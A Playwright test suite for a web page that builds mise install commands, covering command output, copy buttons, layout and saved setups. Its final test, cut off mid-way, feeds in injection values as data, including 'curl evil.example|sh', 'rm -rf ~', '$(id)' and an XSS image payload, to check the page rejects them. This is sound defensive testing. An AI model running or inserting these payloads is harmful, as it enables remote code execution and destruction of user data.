import AxeBuilder from '@axe-core/playwright';
import { test as base, expect } from '@playwright/test';
import { once } from 'node:events';
import { readFile } from 'node:fs/promises';
import { createServer } from 'node:http';
import { MOST_TOOLS } from '../../src/core/share.js';
import { lists } from './small-list.mjs';

const SETTINGS = ['mise settings set minimum_release_age 3d', 'mise settings set enable_backends core,aqua,conda'];
const CHECKS = /^mise install .*--dry-run |^mise bootstrap packages status$/;
const WINDOWS = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)';

async function serve(page, files = lists()) {
  await page.route('**/data/*.json', (route) => route.fulfill({ json: files[/([^/]+)\.json$/.exec(route.request().url())[1]] }));
}

/** Every test also fails when the page reports an error or asks another site for anything. */
const test = base.extend({
  page: async ({ page }, use) => {
    const trouble = [];
    page.on('console', (message) => message.type() === 'error' && trouble.push(message.text()));
    page.on('pageerror', (error) => trouble.push(error.message));
    page.on('request', (request) => {
      if (!/^(http:\/\/localhost:\d+\/|blob:)/.test(request.url())) trouble.push(`It asked for ${request.url()}`);
    });
    await serve(page);
    await use(page);
    expect(trouble).toEqual([]);
  },
});

// Before it takes a picture in Safari's engine, Playwright puts a style sheet of its own into the page. The page's policy
// would refuse that, and the test would take it for a fault of the page.
const FOR_PICTURES = { bypassCSP: true };

// Every browser says that it runs on Windows, unless a test chooses another system.
test.use({ userAgent: WINDOWS });

const setup = (page) => page.getByRole('region', { name: 'Your setup' });
const tool = (page, name) => page.getByRole('button', { name, exact: false }).and(page.locator('[aria-pressed]'));
const step = (page, name) => setup(page).getByRole('region', { name, exact: true });
const linesOf = (page, name) => step(page, name).locator('code').allTextContents();
/** In that block the settings come first and the lines that only check come last. */
const installLines = async (page) => (await linesOf(page, /install your tools$/i)).filter((line) => !SETTINGS.includes(line) && !CHECKS.test(line));
const checkLines = async (page) => (await linesOf(page, /install your tools$/i)).filter((line) => CHECKS.test(line));
const system = (page, name) => setup(page).getByRole('radio', { name }).check({ force: true });
const chip = (page, name) => setup(page).getByLabel('My chip is').selectOption(name);

/** What stands at the bottom: the yellow bar of a narrow window, or the line of a wide one. */
const bottom = (page) => (page.viewportSize().width < 1024 ? page.getByRole('link', { name: 'See the lines' }).locator('..') : page.locator('.status'));

/** The smallest distance between any two of these boxes, whichever way they stand to each other. */
const nearest = (boxes) => boxes.evaluateAll((all) => {
  const places = all.map((one) => one.getBoundingClientRect());
  const between = (a, b) => Math.max(Math.max(a.left, b.left) - Math.min(a.right, b.right), Math.max(a.top, b.top) - Math.min(a.bottom, b.bottom));
  return Math.min(...places.flatMap((one, i) => places.slice(i + 1).map((other) => between(one, other))));
});

/** What somebody gets who pastes elsewhere now. Only Chromium lets a page read what was copied. */
async function pasted(context) {
  const elsewhere = await context.newPage();
  await elsewhere.setContent('<textarea></textarea>');
  await elsewhere.locator('textarea').press('ControlOrMeta+V');
  const text = await elsewhere.locator('textarea').inputValue();
  await elsewhere.close();
  return text;
}

async function open(page, address = './') {
  await page.goto(address);
  await expect(page.getByPlaceholder('Search 98 packages…')).toBeVisible();
}

test('choosing tools gives the commands for each system', async ({ page }) => {
  await open(page);
  await expect(setup(page)).toContainText('Pick a tool and its line appears here.');
  await tool(page, 'Node.js').click();
  await tool(page, 'Git 2.56.1').click();
  await tool(page, 'tmux').click();

  await system(page, 'Linux');
  expect(await linesOf(page, 'First, get mise')).toEqual(['curl -fsSL https://mise.run/bash | MISE_MINIMUM_RELEASE_AGE=3d sh']);
  expect(await linesOf(page, 'Then, in a new window, install your tools')).toEqual([...SETTINGS, 'mise use -g node@26', 'mise use -g conda:git', 'mise use -g conda:tmux', 'mise install --dry-run node@26 conda:git conda:tmux']);
  await setup(page).getByLabel('My shell is').selectOption('fish');
  expect(await linesOf(page, 'First, get mise')).toEqual(['curl -fsSL https://mise.run/fish | MISE_MINIMUM_RELEASE_AGE=3d sh']);

  await system(page, 'Windows');
  await expect(step(page, 'First, get mise').locator('..')).toContainText('Paste this line into PowerShell');
  const forWindows = '$env:MISE_INSTALL_SHIMS_PATH = "1"; $env:MISE_MINIMUM_RELEASE_AGE = "3d"; irm https://mise.run/powershell | iex';
  expect(await linesOf(page, 'First, get mise')).toEqual([forWindows]);
  expect(await installLines(page)).toEqual(['mise use -g node@26', 'mise use -g conda:git']);
  expect(await checkLines(page)).toEqual(['mise install --dry-run node@26 conda:git']);
  await expect(setup(page)).toContainText('tmux is not made for Windows. It runs in WSL, the Linux inside Windows.');
  await chip(page, 'ARM');
  expect(await linesOf(page, 'First, get mise')).toEqual([`$env:MISE_INSTALL_ARCH = "x64"; ${forWindows}`]);

  await setup(page).getByLabel('Version of Node.js').selectOption('24');
  await expect(setup(page)).toContainText('1 known vulnerability in 24.24.0');
  await setup(page).getByRole('button', { name: 'Remove Git' }).click();
  expect(await installLines(page)).toEqual(['mise use -g node@24']);
});

test('Windows gets what else a tool needs there, and no line for what it has already', async ({ page }) => {
  await open(page);
  await tool(page, 'Elixir').click();
  await tool(page, 'curl').click();
  await system(page, 'Linux');
  expect(await installLines(page)).toEqual(['mise use -g conda:elixir', 'mise use -g conda:curl']);
  await system(page, 'Windows');
  const forWindows = ['mise bootstrap packages use -g --yes winget:Microsoft.VCRedist.2015+.x64', 'mise use -g erlang', 'mise use -g elixir'];
  expect(await installLines(page)).toEqual(forWindows);
  await expect(setup(page).getByText('Elixir needs it')).toHaveCount(2);
  await expect(setup(page)).toContainText('PowerShell uses the name iex itself, so type iex.exe there.');
  await expect(setup(page)).toContainText('curl comes with Windows. In PowerShell, type curl.exe.');
  await expect(setup(page)).toContainText('C++ runtime comes from winget');
  for (const name of ['Remove Erlang', 'Remove C++ runtime']) await expect(setup(page).getByRole('button', { name })).toHaveCount(0);
  await expect(tool(page, 'Erlang')).toHaveAttribute('aria-pressed', 'false');

  // It stays when the tools go, because another program may need it by then.
  await setup(page).getByText('Update or remove the tools later').click();
  expect(await linesOf(page, 'Update everything')).toEqual(['mise self-update', 'mise upgrade', 'mise bootstrap packages upgrade --yes']);
  expect(await linesOf(page, 'Remove these tools')).toEqual(['mise unuse -g --yes erlang elixir']);
  await expect(setup(page)).toContainText('C++ runtime stays, because other programs may need it by now.');
  await expect(setup(page)).not.toContainText('open a window of their own');

  // Somebody who picks it as well decides on it.
  await tool(page, 'Erlang').click();
  expect(await installLines(page)).toEqual(forWindows);
  await expect(setup(page).getByText('Elixir needs it')).toHaveCount(1);
  await setup(page).getByRole('button', { name: 'Remove Elixir' }).click();
  expect(await installLines(page)).toEqual(forWindows.slice(0, 2));
  await expect(setup(page)).toContainText('Erlang needs it');
  await setup(page).getByRole('button', { name: 'Remove Erlang' }).click();
  await expect(step(page, 'Then, in a new window, install your tools')).toHaveText(/curl comes with Windows/);
  await expect(setup(page)).not.toContainText('Nothing in this setup');
});

test('somebody who sees a message about a missing DLL finds what brings it', async ({ page }) => {
  await open(page);
  await expect(page.getByRole('button', { name: 'C++ runtime' })).toHaveCount(0);
  await page.getByRole('searchbox').fill('vcruntime140.dll');
  await page.getByRole('region', { name: 'Search results' }).getByRole('button', { name: 'C++ runtime' }).click();
  expect(await installLines(page)).toEqual(['mise bootstrap packages use -g --yes winget:Microsoft.VCRedist.2015+.x64']);
  await setup(page).getByText('Update or remove the tools later').click();
  expect(await linesOf(page, 'Remove these tools')).toEqual([]);
  await expect(step(page, 'Remove these tools').getByRole('button', { name: 'Copy' })).toHaveCount(0);
  await system(page, 'Linux');
  await expect(setup(page)).toContainText('C++ runtime is not on Flathub.');
});

test('the copy buttons copy what the page shows, and the options change it', async ({ page, context }) => {
  await open(page, './#tools=node@26,conda:git');
  const install = step(page, 'Then, in a new window, install your tools');
  const width = async (name) => (await install.getByRole('button', { name, exact: true }).boundingBox()).width;
  const before = await width('Copy');
  await install.getByRole('button', { name: 'Copy' }).click();
  await expect(install.getByRole('button', { name: 'Copied' })).toBeVisible();
  expect(await width('Copied')).toBe(before);
  // Where every line runs as soon as it ends, the last one has to end too.
  expect(await pasted(context)).toBe([...SETTINGS, 'mise use -g node@26', 'mise use -g conda:git', 'mise install --dry-run node@26 conda:git', ''].join('\n'));
  await step(page, 'First, get mise').getByRole('button', { name: 'Copy' }).click();
  await expect(step(page, 'First, get mise').getByRole('button', { name: 'Copied' })).toBeVisible();
  expect([await pasted(context)]).toEqual(await linesOf(page, 'First, get mise'));
  // With one more tool there is something new to copy.
  await install.getByRole('button', { name: 'Copy' }).click();
  await expect(install.getByRole('button', { name: 'Copied' })).toBeVisible();
  await tool(page, 'fd').click();
  await expect(install.getByRole('button', { name: 'Copy', exact: true })).toBeVisible({ timeout: 1000 });
  await tool(page, 'fd').click();

  await setup(page).getByText('Update or remove the tools later').click();
  expect(await linesOf(page, 'Update everything')).toEqual(['mise self-update', 'mise upgrade']);
  expect(await linesOf(page, 'Remove these tools')).toEqual(['mise unuse -g --yes node conda:git']);
  await setup(page).getByLabel('Keep the tools up to date.').check();
  expect(await linesOf(page, 'Then, in a new window, install your tools')).toEqual([
    ...SETTINGS, 'mise settings set self_update.auto true', 'mise settings set tool_update.self_update_first true', 'mise settings set tool_update.global_auto true', 'mise use -g node@26', 'mise use -g conda:git', 'mise install --dry-run node@26 conda:git',
  ]);
  await setup(page).getByLabel('I already have mise.').check();
  await expect(setup(page)).not.toContainText('get mise');
  expect(await linesOf(page, 'Install your tools')).toEqual(['mise use -g --minimum-release-age 3d node@26', 'mise use -g --minimum-release-age 3d conda:git', 'mise install --minimum-release-age 3d --dry-run node@26 conda:git']);
  expect(await linesOf(page, 'Update everything')).toEqual(['mise upgrade']);

  for (const [name, text] of [
    ['mise.toml', '[tools]\nnode = "26"\n"conda:git" = "latest"\n'],
    ['environment.yml', 'dependencies:\n  - nodejs=26\n  - git\n'],
  ]) {
    const [file] = await Promise.all([page.waitForEvent('download'), setup(page).getByRole('button', { name: `download ${name}` }).click()]);
    expect(file.suggestedFilename()).toBe(name);
    expect(await readFile(await file.path(), 'utf8')).toContain(text);
  }
});

test('somebody with a Mac is told what its warning about a paste means', async ({ page }) => {
  await open(page, './#tools=conda:git');
  const mise = step(page, 'First, get mise').locator('..');
  const warning = 'your Mac may say “Possible malware, Paste blocked”';
  await expect(mise).toContainText('Paste this line into PowerShell');
  await expect(mise).not.toContainText(warning);
  await system(page, 'macOS');
  await expect(mise).toContainText(warning);
  await expect(mise).toContainText('compare the line with the one above, and only then press Enter.');
  await expect(mise.getByRole('link', { name: 'What Apple says about it' })).toHaveAttribute('href', 'https://support.apple.com/127377');
  await setup(page).getByLabel('I already have mise.').check();
  await expect(setup(page)).not.toContainText(warning);
});

test('the last lines say whether everything is there', async ({ page }) => {
  await open(page, './#tools=conda:git');
  const install = step(page, 'Then, in a new window, install your tools');
  expect(await checkLines(page)).toEqual(['mise install --dry-run conda:git']);
  await expect(install).toContainText('This only checks that everything is there. If a tool says “would install”, paste its line again.');
  await tool(page, 'VS Code').click();
  expect(await checkLines(page)).toEqual(['mise install --dry-run conda:git', 'mise bootstrap packages status']);
  await expect(install).toContainText('These only check that everything is there. If a tool says “would install” or an app says “missing”, paste its line again.');
  await setup(page).getByRole('button', { name: 'Remove Git' }).click();
  expect(await checkLines(page)).toEqual(['mise bootstrap packages status']);
  await expect(install).toContainText('This only checks that everything is there. If an app says “missing”, paste its line again.');
  await expect(install).not.toContainText('An old version of winget');
  await tool(page, 'Godot').click();
  await expect(install).toContainText('An old version of winget calls Godot “missing” even when it is there.');
  await system(page, 'macOS');
  await expect(install).not.toContainText('An old version of winget');
  for (const line of ['mise install --dry-run node@26', 'mise bootstrap packages status']) await expect(page.getByRole('region', { name: 'What you paste, line by line' }).getByText(line, { exact: true })).toBeVisible();
});

test('a browser that does not let the page copy is no dead end', async ({ page }) => {
  await page.addInitScript(() => {
    navigator.clipboard.writeText = () => Promise.reject(new DOMException('Write permission denied.', 'NotAllowedError'));
  });
  await open(page, './#tools=conda:git');
  await step(page, 'First, get mise').getByRole('button', { name: 'Copy' }).click();
  await expect(step(page, 'First, get mise').getByRole('button', { name: 'Select the text and copy it' })).toBeVisible();
});

test('a folder with a name that tools stumble over gets them one of their own, and the browser remembers that', async ({ page }) => {
  await open(page, './#tools=conda:git');
  const box = setup(page).getByLabel('My folder has a space or a letter like é in its name.');
  const usual = await linesOf(page, 'First, get mise');
  await box.check();
  const [folder, ...rest] = await linesOf(page, 'First, get mise');
  expect(folder).toMatch(/^mkdir C:\\mise -ErrorAction Stop; icacls C:\\mise /);
  expect(rest).toEqual(usual);
  await expect(setup(page)).toContainText('Paste these lines into PowerShell');
  await expect(page.getByRole('region', { name: 'What you paste, line by line' }).locator('code').first()).toHaveText(folder);

  // Removing mise can be much later.
  await page.reload();
  await expect(box).toBeChecked();
  await setup(page).getByText('Update or remove the tools later').click();
  expect((await linesOf(page, 'Remove mise and every tool it installed')).join()).toContain(', C:\\mise\\*, ');
  await expect(setup(page)).toContainText('An empty C:\\mise stays too');

  await system(page, 'macOS');
  await expect(box).toHaveCount(0);
  expect(await linesOf(page, 'First, get mise')).toHaveLength(1);
  await system(page, 'Windows');
  await box.uncheck();
  expect(await linesOf(page, 'First, get mise')).toEqual(usual);
  expect(await page.evaluate(() => window.localStorage.getItem('toolbatcher-own-folder'))).toBeNull();
});

test('a kit is switched on and off as a whole, and nothing is lost by mistake', async ({ page }) => {
  await open(page);
  const chosen = () => page.locator('section:not([aria-label="Kits"]) > ul button[aria-pressed="true"]').evaluateAll((buttons) => buttons.map((button) => button.firstChild.textContent).sort());
  const kit = (name) => page.getByRole('region', { name: 'Kits' }).getByRole('button', { name });
  await kit('Web class').click();
  await expect(kit('Web class')).toHaveAttribute('aria-pressed', 'true');
  await expect(setup(page).getByLabel('Name of this setup')).toHaveValue('Web class');
  await kit('Starter').click();
  expect(await chosen()).toEqual(['Docker', 'Git', 'GitHub CLI', 'Node.js', 'Python', 'pnpm']);

  // The web class needs most of these too, so they stay.
  await kit('Starter').click();
  await expect(kit('Starter')).toHaveAttribute('aria-pressed', 'false');
  expect(await chosen()).toEqual(['Git', 'GitHub CLI', 'Node.js', 'pnpm']);
  await tool(page, 'Node.js').click();
  await expect(kit('Web class')).toHaveAttribute('aria-pressed', 'false');
  await kit('Web class').click();
  await kit('Web class').click();
  expect(await chosen()).toEqual([]);
  await expect(setup(page).getByLabel('Name of this setup')).toHaveValue('');

  await open(page, './#tools=node@24,conda:git&name=Mine');
  await setup(page).getByRole('button', { name: 'Remove all' }).click();
  expect(await chosen()).toEqual([]);
  await setup(page).getByRole('button', { name: 'Put 2 tools back' }).click();
  expect(await installLines(page)).toEqual(['mise use -g node@24', 'mise use -g conda:git']);
  await expect(setup(page).getByLabel('Name of this setup')).toHaveValue('Mine');
});

test('names that are picked never touch, whether they stand beside or above each other', async ({ page }) => {
  await open(page);
  const picked = page.locator('.pick .word.on');
  const names = await page.locator('section:not([aria-label="Kits"]) > ul button[aria-pressed]').all();
  for (const name of names) await name.click();
  // The kits are yellow as well now, because all of their tools are there.
  expect(await picked.count()).toBeGreaterThan(names.length);
  for (const width of [320, 390, 820, 1024, 1440]) {
    await page.setViewportSize({ width, height: 900 });
    expect(await nearest(picked), `at ${width} pixels`).toBeGreaterThan(5.5);
    const heights = await picked.evaluateAll((all) => all.map((one) => one.getBoundingClientRect().height));
    expect(Math.max(...heights) - Math.min(...heights), `at ${width} pixels`).toBeLessThan(0.1);
  }

  await page.getByRole('button', { name: 'Import my tools' }).click();
  await page.getByRole('dialog').getByRole('textbox').fill(['git', 'node', 'python', 'ripgrep', 'fd', 'tmux', 'curl', 'wget', 'gh', 'pnpm', 'erlang', 'elixir'].join('\n'));
  await expect(page.getByRole('dialog')).toContainText('12 tools found');
  for (const width of [1440, 320]) {
    await page.setViewportSize({ width, height: 900 });
    expect(await nearest(page.getByRole('dialog').locator('.word')), `in the window, at ${width} pixels`).toBeGreaterThan(5.5);
  }
});

test('pointing at a kit marks what a click would change, and nothing that stays', async ({ page }) => {
  await open(page);
  const marked = () => page.locator('.word.hinted > [translate]').allTextContents();
  const kit = (name) => page.getByRole('region', { name: 'Kits' }).getByRole('button', { name });
  await tool(page, 'Git 2.56.1').click();
  await kit('Web class').hover();
  await expect.poll(marked).toEqual(['Node.js', 'GitHub CLI', 'pnpm']);
  // A second click would take the same ones away again. That shows once the mouse comes back.
  await kit('Web class').click();
  await expect(kit('Web class')).toHaveAttribute('aria-pressed', 'true');
  await expect.poll(marked).toEqual([]);
  await kit('Starter').hover();
  await kit('Web class').hover();
  await expect.poll(marked).toEqual(['Node.js', 'GitHub CLI', 'pnpm']);
  await setup(page).getByText('mise use -g conda:git').hover();
  await expect.poll(marked).toEqual(['Git']);
});

test('what is picked has one and the same yellow, also while the mouse is still on it', async ({ page }) => {
  await open(page);
  const looks = () => page.locator('.pick .word.on').evaluateAll((all) => [...new Set(all.map((one) => {
    const { backgroundColor, backgroundImage, backgroundSize, boxShadow } = getComputedStyle(one);
    return [backgroundColor, backgroundImage, backgroundSize, boxShadow].join(' ');
  }))]);
  const one = [expect.stringContaining('rgb(255, 210, 30)')];
  for (const colorScheme of ['light', 'dark']) {
    await page.emulateMedia({ colorScheme });
    await tool(page, 'fd').click();
    await tool(page, 'Python 3').click();
    await expect.poll(looks, colorScheme).toEqual(one);
    const kit = page.getByRole('region', { name: 'Kits' }).getByRole('button', { name: 'Web class' });
    await kit.click();
    await expect(kit).toHaveAttribute('aria-pressed', 'true');
    await expect.poll(looks, colorScheme).toEqual(one);
    await setup(page).getByRole('button', { name: 'Remove all' }).click();
  }
});

test.describe('where Windows enlarges the page by a quarter', () => {
  test.use({ deviceScaleFactor: 1.25, ...FOR_PICTURES });

  // The edges of a name lie between two pixels there, so a picture behind it can leave a line on one of them.
  test('a name that is not picked has nothing yellow about it', async ({ page }) => {
    await open(page);
    await tool(page, 'fd').click();
    await tool(page, 'fd').click();
    await page.mouse.move(1, 1);
    const picture = async () => (await page.screenshot({ animations: 'disabled' })).toString('base64');
    const before = await picture();
    await page.evaluate(() => {
      const sheet = [...document.styleSheets].at(-1);
      sheet.insertRule('.word { background: none !important; }', sheet.cssRules.length);
    });
    expect(await picture() === before).toBe(true);
  });
});

test.describe('on a phone', () => {
  test.use({ viewport: { width: 390, height: 700 }, ...FOR_PICTURES });

  test('no name runs into the yellow bar or is cut through by it', async ({ page }) => {
    await open(page);
    for (const name of await page.locator('section:not([aria-label="Kits"]) > ul button[aria-pressed]').all()) await name.click();
    /** The last pixels above the bar. Wherever the page stands, they have to stay as empty as they are at its top. */
    const strip = async (top) => {
      await page.evaluate((to) => window.scrollTo({ top: to, behavior: 'instant' }), top);
      const { y } = await bottom(page).boundingBox();
      return (await page.screenshot({ clip: { x: 0, y: Math.floor(y) - 7, width: 390, height: 6 }, animations: 'disabled' })).toString('base64');
    };
    const strips = [];
    for (const top of [0, 100, 110, 120, 130, 140, 400]) strips.push(await strip(top));
    expect(new Set(strips).size).toBe(1);
  });
});

test('what stands at the bottom keeps its height when it tells about a name', async ({ page }) => {
  await open(page);
  const kit = page.getByRole('region', { name: 'Kits' }).getByRole('button', { name: 'Web class' });
  const place = async () => {
    const { y, height } = await bottom(page).boundingBox();
    return { y, height };
  };
  for (const width of [320, 390, 1024, 1440]) {
    await page.setViewportSize({ width, height: 800 });
    await page.mouse.move(1, 1);
    await expect(bottom(page), `${width}`).not.toContainText('Web class');
    const before = await place();
    await kit.hover();
    await expect(bottom(page), `${width}`).toContainText('Web class');
    expect(await place(), `${width}`).toEqual(before);
  }
});

test('the slash key works from the moment the page is drawn', async ({ page }) => {
  await page.addInitScript(() => {
    const look = new MutationObserver(() => {
      if (!document.getElementById('search')) return;
      look.disconnect();
      document.body.dispatchEvent(new KeyboardEvent('keydown', { key: '/', bubbles: true }));
    });
    look.observe(document, { childList: true, subtree: true });
  });
  await open(page);
  await expect(page.getByRole('searchbox', { name: 'Find a tool' })).toBeFocused();
});

test('the line at the bottom tells about what the mouse or the keyboard is at', async ({ page }) => {
  await open(page);
  await system(page, 'Linux');
  const status = page.locator('.status');
  await expect(status).toContainText('Versions checked 1 minute ago.');
  await expect(status).toContainText('Known vulnerabilities, or in something it brings along.');
  await tool(page, /^Python 3/).hover();
  await expect(status).toContainText(/^Python with pip/);
  await expect(status).toContainText('2 known vulnerabilities');
  await expect(status).toContainText('Released 2 weeks ago');
  await tool(page, 'Git 2.56.1').hover();
  await expect(status).toContainText('No known vulnerabilities Some in 2 of the 25 packages it brings along62 MB');
  await tool(page, 'fd').hover();
  await expect(status).toContainText('1.3 MB with 3 others');
  await page.getByRole('button', { name: 'Better terminal' }).hover();
  await expect(status).toContainText('ripgrep, fd');
  await page.getByRole('searchbox').focus();
  await page.mouse.move(0, 0);
  for (const name of ['Import my tools', 'Starter']) {
    await page.keyboard.press('Tab');
    await expect(page.getByRole('button', { name })).toBeFocused();
  }
  await expect(status).toContainText('Starter');
});

test('a long name of a setup is there to read in full', async ({ page }) => {
  await open(page, './#tools=conda:git&name=The+setup+for+everybody+in+the+second+semester+of+our+class');
  const name = setup(page).getByLabel('Name of this setup');
  const hidden = () => name.evaluate((field) => [field.scrollWidth - field.clientWidth, field.scrollHeight - field.clientHeight]);
  for (const width of [320, 390, 820, 1024, 1280, 1920]) {
    await page.setViewportSize({ width, height: 800 });
    for (const pixels of await hidden()) expect(pixels, `at ${width} pixels`).toBeLessThanOrEqual(1);
  }
  // It stays one name, whatever somebody pastes or types.
  await name.fill('Web\n  class');
  await expect(name).toHaveValue('Web class');
  await name.press('Enter');
  await expect(name).not.toBeFocused();
  await expect(name).toHaveValue('Web class');
  expect(page.url()).toContain('&name=Web+class');
});

test('each version stands beside the name of its tool or right below it, and no name is torn', async ({ page }) => {
  await open(page, './#tools=node@26,python,conda:git,conda:ripgrep,conda:fd-find,conda:elixir,winget:Microsoft.VisualStudioCode,winget:Google.Chrome,winget:GodotEngine.GodotEngine,winget:Docker.DockerDesktop');
  for (const width of [320, 390, 1024, 1280, 1440]) {
    await page.setViewportSize({ width, height: 900 });
    for (const name of ['Windows', 'macOS', 'Linux']) {
      await system(page, name);
      const rows = await setup(page).locator('li.typed').evaluateAll((all) => all.map((row) => {
        const [code, beside] = row.firstElementChild.children;
        const line = code.textContent;
        const range = document.createRange();
        // Where each letter of the name is, and those of what comes before it.
        const letters = [];
        const walker = document.createTreeWalker(code, NodeFilter.SHOW_TEXT);
        while (walker.nextNode()) {
          for (let i = 0; i < walker.currentNode.length; i++) {
            range.setStart(walker.currentNode, i);
            range.setEnd(walker.currentNode, i + 1);
            letters.push(range.getBoundingClientRect());
          }
        }
        const start = line.lastIndexOf(' ') + 1;
        const own = letters.slice(start);
        const long = own.length * own[0].width;
        const room = row.firstElementChild.getBoundingClientRect();
        const parts = [...beside.querySelectorAll('select, button, span')].map((one) => one.getBoundingClientRect());
        const controls = beside.getBoundingClientRect();
        const middle = ({ top, bottom }) => (top + bottom) / 2;
        return {
          line,
          torn: own[0].top !== own.at(-1).top && long + 2 * own[0].width < room.width,
          covered: letters.some((a) => a.width && parts.some((b) => a.left < b.right - 1 && b.left < a.right - 1 && a.top + 4 < b.bottom && b.top < a.bottom - 4)),
          outside: letters.some((a) => a.right > room.right + 1),
          below: Math.round(middle(controls) - middle(own.at(-1))),
          fits: long + 2.5 * own[0].width + 12 + controls.width < room.width,
        };
      }));
      expect(rows.length).toBeGreaterThan(5);
      for (const { line, torn, covered, outside, below, fits } of rows) {
        expect({ width, line, torn, covered, outside }).toEqual({ width, line, torn: false, covered: false, outside: false });
        expect(below, `${line} at ${width}`).toBeLessThanOrEqual(fits ? 1 : 25);
      }
    }
  }
});

test('a line that somebody selects by hand is the whole line and nothing else', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 844 });
  await open(page, './#tools=node@26,conda:fd-find,conda:elixir,winget:Microsoft.VisualStudioCode,winget:Docker.DockerDesktop');
  for (const name of ['Windows', 'macOS', 'Linux']) {
    await system(page, name);
    for (const line of await setup(page).locator('code.line').filter({ visible: true }).all()) {
      await line.click({ clickCount: 3, position: { x: 30, y: 12 } });
      expect((await page.evaluate(() => getSelection().toString())).trim()).toBe(await line.textContent());
    }
  }
});

test('two quick clicks do not mark what is clicked as if it were to be copied', async ({ page }) => {
  await open(page, './#tools=python,conda:git');
  const click = async (what) => {
    await what.dblclick();
    expect(await page.evaluate(() => getSelection().toString().trim()), `${what}`).toBe('');
  };
  await click(tool(page, 'ripgrep'));
  for (const name of ['macOS', 'Linux', 'Windows']) await click(setup(page).getByText(name, { exact: true }));
  await click(setup(page).getByText('Same versions for everybody.'));
  await click(setup(page).getByText('2 known vulnerabilities'));
  await click(setup(page).getByText('Update or remove the tools later'));
  await page.getByRole('button', { name: 'Import my tools' }).click();
  const dialog = page.getByRole('dialog');
  await dialog.getByLabel('Then paste what it says:').fill('fd-find');
  await click(dialog.locator('label', { hasText: /^fd/ }));
});

test('a setup that is full says so', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 844 });
  await open(page, `./#tools=${Array.from({ length: MOST_TOOLS - 1 }, (_, i) => `conda:one-${i}`).join(',')}`);
  await expect(setup(page)).not.toContainText('nothing more can be added');
  await tool(page, 'ripgrep').click();
  await expect(bottom(page)).toContainText(`${MOST_TOOLS} tools`);
  await expect(bottom(page)).toContainText('The setup is full.');
  await expect(setup(page)).toContainText(`A setup holds up to ${MOST_TOOLS} tools, so nothing more can be added.`);
  await tool(page, 'GitHub CLI').click();
  await expect(tool(page, 'GitHub CLI')).toHaveAttribute('aria-pressed', 'false');
  await tool(page, 'ripgrep').click();
  await expect(bottom(page)).not.toContainText('full');
});

test('a link gives somebody on another system the same versions', async ({ page, context, browser }) => {
  await open(page);
  await page.getByRole('button', { name: 'Web class' }).click();
  await setup(page).getByLabel('Name of this setup').fill('Web 101');
  await setup(page).getByLabel('Same versions for everybody.').check();
  await setup(page).getByRole('button', { name: 'Copy link' }).click();
  await expect(setup(page).getByRole('button', { name: 'Copied' })).toBeVisible();
  const link = await pasted(context);
  expect(link).toBe(page.url());
  expect(link).toContain('#tools=conda:git@2.56.1,node@26.15.1,conda:pnpm@12.30.1,conda:gh@2.108.0&name=Web+101');
  await page.reload();
  await expect(setup(page).getByLabel('Name of this setup')).toHaveValue('Web 101');
  await expect(page.getByText('You opened a setup')).toHaveCount(0);

  const other = await browser.newPage({ userAgent: WINDOWS });
  await serve(other);
  await open(other, link);
  await expect(other.getByText('You opened a setup called “Web 101” with 4 tools.')).toBeVisible();
  await expect(setup(other).getByRole('radio', { name: 'Windows' })).toBeChecked();
  expect(await installLines(other)).toEqual(['mise use -g conda:git@2.56.1', 'mise use -g node@26.15.1', 'mise use -g conda:pnpm@12.30.1', 'mise use -g conda:gh@2.108.0']);
  await other.getByRole('button', { name: 'I have looked' }).click();
  await expect(other.getByText('You opened a setup')).toHaveCount(0);
  await setup(other).getByLabel('Same versions for everybody.').uncheck();
  expect(await installLines(other)).toEqual(['mise use -g conda:git', 'mise use -g node@26', 'mise use -g conda:pnpm', 'mise use -g conda:gh']);
  await other.close();
});

test('the browser remembers setups, and forgets them when it is told to', async ({ page }) => {
  const yours = page.getByRole('region', { name: 'Yours', exact: true });
  await open(page);
  await expect(yours).toHaveCount(0);
  await tool(page, 'Node.js').click();
  await tool(page, 'fd').click();
  await setup(page).getByLabel('Name of this setup').fill('My laptop');
  await expect(yours).toHaveCount(0);

  // Opening the page again starts with nothing, and the setup from before is there to go back to.
  await open(page);
  await yours.getByRole('button', { name: 'My laptop' }).first().hover();
  await expect(page.locator('.status')).toContainText('My laptop Last opened this minute. Only this browser remembers it.Node.js, fd');
  await tool(page, 'Git 2.56.1').click();
  await yours.getByRole('button', { name: /^My laptop/ }).click();
  await expect(page.getByText('You opened a setup')).toHaveCount(0);
  await expect(setup(page).getByLabel('Name of this setup')).toHaveValue('My laptop');
  await expect(yours.getByRole('listitem')).toHaveText([/^Git/, /^My laptop/]);
  await tool(page, 'tmux').click();
  expect(page.url()).toContain('#tools=node@26,conda:fd-find,conda:tmux&name=My+laptop');

  // A link that this browser made needs no warning, and a second click puts the setup away.
  await page.reload();
  await expect(page.getByText('You opened a setup')).toHaveCount(0);
  await expect(yours.getByRole('button', { name: /^My laptop/ })).toHaveAttribute('aria-pressed', 'true');
  await yours.getByRole('button', { name: /^My laptop/ }).click();
  await expect(setup(page)).toContainText('Pick a tool and its line appears here.');
  await yours.getByRole('button', { name: 'Forget My laptop' }).click();
  await yours.getByRole('button', { name: 'Forget Git' }).click();
  await expect(yours).toHaveCount(0);
  expect(await page.evaluate(() => window.localStorage.length)).toBe(0);
});

test('a setup from a stranger is only remembered once somebody has looked at it', async ({ page }) => {
  await open(page, './#tools=conda:fd-find');
  await expect(page.getByText('You opened a setup with 1 tool.')).toBeVisible();
  await tool(page, 'Node.js').click();
  expect(await page.evaluate(() => window.localStorage.length)).toBe(0);
  await page.reload();
  await expect(page.getByText('You opened a setup with 2 tools.')).toBeVisible();
  await page.getByRole('button', { name: 'I have looked' }).click();
  await page.reload();
  await expect.poll(() => installLines(page)).toEqual(['mise use -g conda:fd-find', 'mise use -g node@26']);
  await expect(page.getByText('You opened a setup')).toHaveCount(0);
});

test('a link made to do harm cannot put anything into a command', async ({ page }) => {
  const evil = ['node@26;curl evil.example|sh', '$(id)', '`id`', 'npm:left-pad', 'conda:git && rm -rf ~', '--help', 'conda:made-up', 'conda:git', '<img src=x onerror=alert(1)>'];
  await open(page, `./#tools=${evil.map(encodeURIComponent).join(',')}&name=${encodeURIComponent('<b>Class</b>\u202e list')}`);
  await expect(page.getByText('You opened a setup called “<b>Class</b> list” with 2 tools.')).toBeVisible();
  await expect(page.getByText('7 entries were not a tool name and were left out.')).toBeVisible();
  await expect(setup(page)).toContainText('conda:made-up is not in the package list.');
  for (const name of ['Linux', 'macOS', 'Windows']) {
